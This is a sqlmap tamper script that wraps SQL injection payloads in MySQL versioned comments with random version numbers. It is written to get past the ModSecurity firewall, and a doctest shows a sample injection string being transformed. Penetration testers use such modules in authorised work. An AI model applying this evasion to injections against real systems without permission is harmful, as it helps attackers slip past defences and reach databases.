#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import os

from lib.core.common import randomInt
from lib.core.common import singleTimeWarnMessage
from lib.core.common import splitOriginalValue
from lib.core.enums import DBMS
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGHER

def dependencies():
    singleTimeWarnMessage("tamper script '%s' is only meant to be run against %s" % (os.path.basename(__file__).split(".")[0], DBMS.MYSQL))

def tamper(payload, **kwargs):
    """
    Encloses the complete query with (MySQL) versioned comment

    Requirement:
        * MySQL

    Tested against:
        * MySQL 5.0

    Notes:
        * Useful to bypass ModSecurity WAF

    >>> import random
    >>> random.seed(0)
    >>> tamper('1 AND 2>1--')
    '1 /*!30963AND 2>1*/--'
    """

    prefix, payload = splitOriginalValue(payload)
    if prefix:
        return prefix + tamper(payload, **kwargs)

    retVal = payload

    if payload:
        postfix = ''
        for comment in ('#', '--', '/*'):
            if comment in payload:
                postfix = payload[payload.find(comment):]
                payload = payload[:payload.find(comment)]
                break
        if ' ' in payload:
            prefix, query = payload.split(' ', 1)

            for quote in ('\'', '"'):
                if query.count(quote) % 2:      # Note: string being closed by the original statement (e.g. 1' AND 'a'='a) can't be inside of the comment
                    query, postfix = query[:query.rindex(quote)], query[query.rindex(quote):] + postfix

            retVal = "%s /*!30%s%s*/%s" % (prefix, randomInt(3), query, postfix)

    return retVal
